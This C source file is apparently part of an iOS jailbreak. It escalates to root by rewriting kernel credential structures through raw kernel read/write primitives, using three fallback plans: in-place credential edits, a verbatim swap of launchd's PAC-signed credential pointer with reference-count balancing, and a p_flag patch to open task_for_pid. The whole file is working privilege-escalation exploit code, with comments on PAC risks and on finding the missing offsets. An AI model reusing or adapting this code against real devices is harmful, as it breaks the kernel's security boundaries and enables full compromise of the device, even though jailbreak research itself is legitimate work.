// jb_root.c — orchestrator: plan A (jb_cred.c, in-place integers) ->
// plan B (verbatim cred swap) -> plan C (integer flags, FILL-gated).
// Returns 0 when ANY plan succeeded (check getuid() for root status);
// otherwise the last credential-plan error. Every failure of A and B
// leaves the world exactly as it was: pointers restored, holds undone.
#include <unistd.h>
#include <string.h>
#include "jb_proto.h"

// ---- plan C: FILL table (zero = plan C refuses to run) ---------------
// g_fill_off_proc_p_flag: offset of proc->p_flag in struct proc.
//   NOT derivable on 23B85 (stripped: no CTF, no DWARF, empty symtab)
//   and NOT scannable: it is a WRITE target — scanning would bless a
//   random dword as "flags" and the patch would corrupt our own proc.
//   How to obtain: lldb `ptype /o struct proc` against a debug
//   kernelcache for build 23B85, or a published offsets table for
//   this exact build when one appears. Until then: 0, plan C off.
// g_fill_mask_proc_tfp_ok: bit(s) in p_flag that make task_for_pid
//   accept our proc. How to obtain: the device probe — if tfp fails
//   even AS ROOT (jb_stage_host_port -82), the gate is AMFI/sandbox,
//   not p_flag, and this FILL stays 0 BY DESIGN.
uint32_t g_fill_off_proc_p_flag  = 0;    // FILL
uint32_t g_fill_mask_proc_tfp_ok = 0;    // FILL

// ---- plan B: verbatim swap of init's signed credential ---------------
// Copy pid 1's p_ucred SLOT BYTES (PAC signature travels with them)
// into ours, with a matching cr_ref hold on init's object — our proc
// will cred_dec() it on exit, and an unbalanced dec would free
// launchd's credential under it (panic far away, hard to map).
// Risk (documented): if XNU signs that field per-LOCATION, init's
// signature will not authenticate in our slot -> panic on first cred
// use -> reboot to stock (zero flash writes, no restore needed).
// Plan A runs first precisely because it never moves a pointer.
int jb_root_swap(struct jb_ctx *c)
{
    if (!c || !c->cred) return -110;

    uint64_t me   = jb_stage_proc_of_pid((int)getpid());
    uint64_t init = jb_stage_proc_of_pid(1);
    if (!me) return -111;
    if (!init || init == me) return -112;

    uint64_t my_slot = jb_stage_cred_slot(me);
    uint64_t in_slot = jb_stage_cred_slot(init);
    if (!my_slot || !in_slot || my_slot == in_slot) return -113;

    // RAW 8 bytes of init's slot — not the stripped value
    uint64_t raw = 0;
    if (raw_kread(in_slot, &raw, 8)) return -114;
    if (!jb_is_kptr(jb_pac_strip(raw))) return -114;

    uint64_t init_cred = 0;
    if (jb_stage_cred_get(init, &init_cred)) return -115;

    // hold FIRST: from here on every exit path must undo it
    uint64_t ref = 0, ref1 = 0;
    if (raw_kread(init_cred + 16, &ref, 8)) return -115;
    ref1 = ref + 1;
    if (raw_kwrite(init_cred + 16, &ref1, 8)) return -116;

    uint64_t old = 0;
    if (raw_kread(my_slot, &old, 8)) {
        raw_kwrite(init_cred + 16, &ref, 8);       // undo hold
        return -117;
    }

    if (jb_stage_cred_set(me, raw)) {
        raw_kwrite(init_cred + 16, &ref, 8);       // undo hold
        return -118;
    }

    // verify both halves: the slot carries init's bytes, AND the
    // kernel agrees we are root through the normal syscall path
    uint64_t back = 0;
    if (raw_kread(my_slot, &back, 8) || back != raw || getuid() != 0) {
        if (raw_kwrite(my_slot, &old, 8))
            jb_log("rootB: CRITICAL slot undo failed");
        if (raw_kwrite(init_cred + 16, &ref, 8))
            jb_log("rootB: CRITICAL hold undo failed");
        return -119;
    }
    return 0;
}

// ---- plan C: integer flag patch (FILL-gated) --------------------------
// Left patched DELIBERATELY: restoring before jb_stage_host_port()
// would re-close the gate this plan exists to open. Bits live in OUR
// proc only; the original value is logged for the revert write.
int jb_root_flags(struct jb_ctx *c)
{
    if (!c) return -121;
    if (!g_fill_off_proc_p_flag || !g_fill_mask_proc_tfp_ok) {
        jb_log("rootC: unavailable (FILL=0) — see FILL notes in jb_root.c");
        return -120;
    }

    uint64_t me = jb_stage_proc_of_pid((int)getpid());
    if (!me) return -122;

    uint32_t flags = 0;
    if (raw_kread(me + g_fill_off_proc_p_flag, &flags, 4)) return -122;
    uint32_t patched = flags | g_fill_mask_proc_tfp_ok;
    jb_log("rootC: p_flag 0x%x -> 0x%x (revert: write back 0x%x)",
           flags, patched, flags);

    if (kwrite(me + g_fill_off_proc_p_flag, &patched, 4)) return -123;

    uint32_t back = 0;
    if (raw_kread(me + g_fill_off_proc_p_flag, &back, 4) ||
        back != patched)
        return -124;
    return 0;
}

// ---- orchestrator -----------------------------------------------------
// A -> B -> C. A and B are full root (uid 0); C only relaxes integer
// flags — if ONLY C succeeded, getuid() still tells the truth, and
// run_chain reports it. Return 0 = at least one plan took effect.
int jb_root(struct jb_ctx *c)
{
    if (!c || !c->cred) return -99;

    int rc = jb_root_cred(c);
    if (rc == 0) { jb_log("root: plan A OK (uid=%d)", (int)getuid()); return 0; }
    jb_log("root: plan A rc=%d, trying B", rc);

    rc = jb_root_swap(c);
    if (rc == 0) { jb_log("root: plan B OK (uid=%d)", (int)getuid()); return 0; }
    jb_log("root: plan B rc=%d, trying C", rc);

    int rcc = jb_root_flags(c);
    if (rcc == 0) { jb_log("root: plan C OK (flags only, uid=%d)", (int)getuid()); return 0; }
    jb_log("root: plan C rc=%d — no plan took effect", rcc);
    return rc;                             // report B's credential error
}
